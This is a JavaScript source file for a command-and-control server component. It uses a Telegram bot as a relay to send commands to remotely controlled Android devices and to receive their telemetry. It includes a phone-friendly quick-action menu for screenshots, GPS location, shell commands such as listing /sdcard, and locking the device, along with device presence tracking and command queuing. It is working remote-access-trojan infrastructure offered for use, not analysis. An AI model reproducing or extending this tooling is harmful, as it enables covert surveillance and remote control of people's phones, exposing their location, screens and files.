// c2-server/telegram.js
//
// Telegram as a third comms channel alongside Direct IPv6 and Render relay.
// Long-polls getUpdates so it works from behind CGNAT (outbound only).
//
// Wire format for device -> C2:
//   LR:<deviceId>:<type>:<base64 json>
//
// Operator -> device:
//   /cmd <deviceId> <payload>
//
// Also exposes inline-keyboard quick actions so I don't have to type the
// whole command string every time I'm on my phone.

const { EventEmitter } = require('events');

const API = 'https://api.telegram.org/bot';

// keep a small ring buffer of queued commands per device so if the device
// reconnects we can flush them. 20 is arbitrary but enough for a shell session.
const MAX_QUEUE = 20;

class TelegramBridge extends EventEmitter {
  constructor(token, chatId, opts = {}) {
    super();
    if (!token) throw new Error('TELEGRAM_BOT_TOKEN is required');
    if (!chatId) throw new Error('TELEGRAM_CHAT_ID is required');

    this.token = token;
    this.chatId = String(chatId);
    this.base = `${API}${token}`;

    this.offset = 0;
    this.polling = false;
    this.pollMs = opts.pollIntervalMs || 1500;

    // deviceId -> { lastSeen, chatId, queue: string[] }
    this.devices = new Map();

    // deviceId -> timeout handle, used by the presence watchdog
    this.presenceTimers = new Map();

    // rolling message counter for rate limiting / debugging
    this._sendCount = 0;
    this._sendWindowStart = Date.now();
  }

  // ---------------- low level ----------------

  async _call(method, body = {}) {
    const res = await fetch(`${this.base}/${method}`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(body),
    });
    const json = await res.json();
    if (!json.ok) {
      throw new Error(`telegram ${method}: ${json.description || 'unknown'}`);
    }
    return json.result;
  }

  // Telegram caps at ~30 msgs/sec per chat. we're nowhere near that but
  // adding a tiny guard so a runaway loop doesn't get the bot throttled.
  _rateGuard() {
    const now = Date.now();
    if (now - this._sendWindowStart > 1000) {
      this._sendWindowStart = now;
      this._sendCount = 0;
    }
    this._sendCount++;
    if (this._sendCount > 25) {
      // basically just yield a moment; not a hard block
      return new Promise(r => setTimeout(r, 250));
    }
    return Promise.resolve();
  }

  // ---------------- outbound ----------------

  async send(text, opts = {}) {
    await this._rateGuard();
    return this._call('sendMessage', {
      chat_id: opts.chatId || this.chatId,
      text,
      parse_mode: opts.parseMode || undefined,
      disable_web_page_preview: true,
      reply_markup: opts.replyMarkup,
    });
  }

  async sendDocument(buffer, filename, caption = '') {
    const form = new FormData();
    form.append('chat_id', this.chatId);
    if (caption) form.append('caption', caption);
    form.append('document', new Blob([buffer]), filename);

    const res = await fetch(`${this.base}/sendDocument`, { method: 'POST', body: form });
    const json = await res.json();
    if (!json.ok) throw new Error(json.description);
    return json.result;
  }

  async sendPhoto(buffer, filename = 'screen.jpg', caption = '') {
    const form = new FormData();
    form.append('chat_id', this.chatId);
    if (caption) form.append('caption', caption);
    form.append('photo', new Blob([buffer]), filename);

    const res = await fetch(`${this.base}/sendPhoto`, { method: 'POST', body: form });
    const json = await res.json();
    if (!json.ok) throw new Error(json.description);
    return json.result;
  }

  // Send a device command. If the device isn't currently known we still
  // post it (the Android side will pick it up on its next poll), but we
  // also stash it in the queue so /flush can resend later.
  async sendCommand(deviceId, payload) {
    const text = `/cmd ${deviceId} ${payload}`;
    const dev = this._touchDevice(deviceId);
    if (dev.queue.length < MAX_QUEUE) dev.queue.push(payload);
    return this.send(text);
  }

  // Manual flush — resends queued commands for a device.
  async flushQueue(deviceId) {
    const dev = this.devices.get(deviceId);
    if (!dev || dev.queue.length === 0) return 0;
    const pending = dev.queue.splice(0, dev.queue.length);
    for (const p of pending) {
      await this.send(`/cmd ${deviceId} ${p}`);
    }
    return pending.length;
  }

  // ---------------- inbound polling ----------------

  startPolling() {
    if (this.polling) return;
    this.polling = true;
    this._loop();
    console.log('[tg] polling started');
  }

  stopPolling() {
    this.polling = false;
    console.log('[tg] polling stopped');
  }

  async _loop() {
    while (this.polling) {
      try {
        const updates = await this._call('getUpdates', {
          offset: this.offset,
          timeout: 25, // long poll
          allowed_updates: ['message', 'callback_query'],
        });

        for (const u of updates) {
          this.offset = u.update_id + 1;
          try {
            await this._dispatchUpdate(u);
          } catch (e) {
            console.error('[tg] dispatch error:', e.message);
          }
        }
      } catch (err) {
        console.error('[tg] poll error:', err.message);
        // back off a bit; token issues shouldn't spin
        await new Promise(r => setTimeout(r, 5000));
      }
    }
  }

  async _dispatchUpdate(u) {
    // inline keyboard button presses
    if (u.callback_query) {
      await this._handleCallback(u.callback_query);
      return;
    }

    const msg = u.message;
    if (!msg) return;

    const text = msg.text || '';

    // telemetry from a device
    if (text.startsWith('LR:')) {
      this._handleTelemetry(msg);
      return;
    }

    // operator commands from the chat
    if (text.startsWith('/cmd ')) {
      const parts = text.split(' ');
      if (parts.length < 3) {
        await this.send('usage: /cmd <deviceId> <payload>');
        return;
      }
      const [, deviceId, ...rest] = parts;
      const payload = rest.join(' ');
      this._touchDevice(deviceId);
      this.emit('operator_command', { deviceId, payload, raw: msg });
      return;
    }

    // builtin commands
    if (text === '/status') return this._cmdStatus();
    if (text === '/devices') return this._cmdDevices();
    if (text.startsWith('/flush ')) {
      const id = text.slice(7).trim();
      const n = await this.flushQueue(id);
      return this.send(`flushed ${n} queued command(s) to ${id}`);
    }
    if (text === '/menu') return this._cmdMenu();

    // anything else -> surface to the dashboard as-is
    this.emit('message', msg);
  }

  _handleTelemetry(msg) {
    // LR:<deviceId>:<type>:<b64>
    const body = msg.text.slice(3);
    const parts = body.split(':');
    if (parts.length < 3) return;

    const deviceId = parts[0];
    const type = parts[1];
    const b64 = parts.slice(2).join(':'); // b64 can contain ':'? technically no, but be safe

    let data = {};
    try {
      data = JSON.parse(Buffer.from(b64, 'base64').toString('utf8'));
    } catch {
      data = { raw: b64 };
    }

    this._touchDevice(deviceId, msg.chat.id);
    this.emit('telemetry', { deviceId, type, data, raw: msg });
  }

  // ---------------- builtin operator commands ----------------

  async _cmdStatus() {
    const lines = ['<b>lab-rats status</b>', ''];
    lines.push(`devices tracked: ${this.devices.size}`);
    for (const [id, d] of this.devices) {
      const age = Math.round((Date.now() - d.lastSeen) / 1000);
      const status = age < 60 ? '🟢 online' : age < 300 ? '🟡 idle' : '🔴 stale';
      lines.push(`  <code>${id}</code> — ${status} (${age}s, q=${d.queue.length})`);
    }
    return this.send(lines.join('\n'), { parseMode: 'HTML' });
  }

  async _cmdDevices() {
    if (this.devices.size === 0) return this.send('no devices seen yet');
    const lines = ['<b>devices</b>'];
    for (const [id, d] of this.devices) {
      lines.push(`<code>${id}</code> seen ${Math.round((Date.now() - d.lastSeen) / 1000)}s ago`);
    }
    return this.send(lines.join('\n'), { parseMode: 'HTML' });
  }

  // Quick-action menu with inline keyboards. This is the feature I end up
  // using most from my phone — full command type-out is painful.
  async _cmdMenu() {
    return this.send('quick actions', {
      replyMarkup: {
        inline_keyboard: [
          [
            { text: '📸 screenshot', callback_data: 'qa:screenshot' },
            { text: '📍 gps', callback_data: 'qa:gps' },
            { text: '🔔 ping', callback_data: 'qa:ping' },
          ],
          [
            { text: '📁 ls sdcard', callback_data: 'qa:shell:ls /sdcard' },
            { text: '🔒 lock', callback_data: 'qa:lock' },
            { text: '💬 toast', callback_data: 'qa:toast:hello' },
          ],
          [
            { text: '📊 status', callback_data: 'sys:status' },
            { text: '📱 devices', callback_data: 'sys:devices' },
          ],
        ],
      },
    });
  }

  async _handleCallback(cb) {
    const data = cb.data || '';
    const from = cb.from?.id;

    // answer the callback so telegram stops the loading spinner
    await this._call('answerCallbackQuery', { callback_query_id: cb.id });

    if (data === 'sys:status') return this._cmdStatus();
    if (data === 'sys:devices') return this._cmdDevices();

    if (data.startsWith('qa:')) {
      const rest = data.slice(3);
      const [kind, ...params] = rest.split(':');
      const payload = params.length ? `${kind}:${params.join(':')}` : kind;

      // Which device? If there's only one, target it. Otherwise ask.
      if (this.devices.size === 0) {
        return this.send('no devices known yet');
      }
      if (this.devices.size === 1) {
        const [id] = this.devices.keys();
        this.emit('operator_command', { deviceId: id, payload });
        return this.send(`sent ${payload} to ${id}`);
      }

      // multiple devices — show a picker
      const buttons = [];
      for (const id of this.devices.keys()) {
        buttons.push([{ text: id, callback_data: `pick:${id}:${payload}` }]);
      }
      return this.send('which device?', {
        replyMarkup: { inline_keyboard: buttons },
      });
    }

    if (data.startsWith('pick:')) {
      const rest = data.slice(5);
      const [deviceId, ...params] = rest.split(':');
      const payload = params.join(':');
      this.emit('operator_command', { deviceId, payload });
      return this.send(`sent ${payload} to ${deviceId}`);
    }
  }

  // ---------------- presence tracking ----------------

  _touchDevice(deviceId, chatId) {
    let dev = this.devices.get(deviceId);
    if (!dev) {
      dev = { lastSeen: Date.now(), chatId: chatId || this.chatId, queue: [] };
      this.devices.set(deviceId, dev);
    } else {
      dev.lastSeen = Date.now();
    }

    // reset the offline timer. if we don't hear from the device for 5 min,
    // drop a note in the chat so I know without having to check /status
    if (this.presenceTimers.has(deviceId)) {
      clearTimeout(this.presenceTimers.get(deviceId));
    }
    const t = setTimeout(() => {
      this.emit('device_offline', deviceId);
      this.send(`⚠️ device <code>${deviceId}</code> silent for 5m`, { parseMode: 'HTML' })
        .catch(() => {});
    }, 5 * 60 * 1000);
    this.presenceTimers.set(deviceId, t);

    return dev;
  }
}

module.exports = { TelegramBridge };
